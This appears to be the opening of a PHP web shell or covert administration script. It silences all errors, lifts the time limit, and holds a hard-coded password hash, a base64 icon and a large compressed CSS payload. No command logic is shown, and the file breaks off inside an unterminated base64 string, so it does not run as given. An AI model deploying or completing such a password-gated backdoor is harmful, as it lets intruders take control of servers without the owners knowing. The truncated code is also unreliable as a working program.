<?php
@ini_set('display_errors', '0');
@error_reporting(0);
@set_time_limit(0);
@date_default_timezone_set('UTC');

const SYN_PASS = '$2y$10$XmaDfpo5q6gPgRBYc2.gMOwdV6lpP1SlWHzMEUlWtZoyewP2ZEHBC';

const ICON = 'data:image/png;base64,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';
const CSS_B64 = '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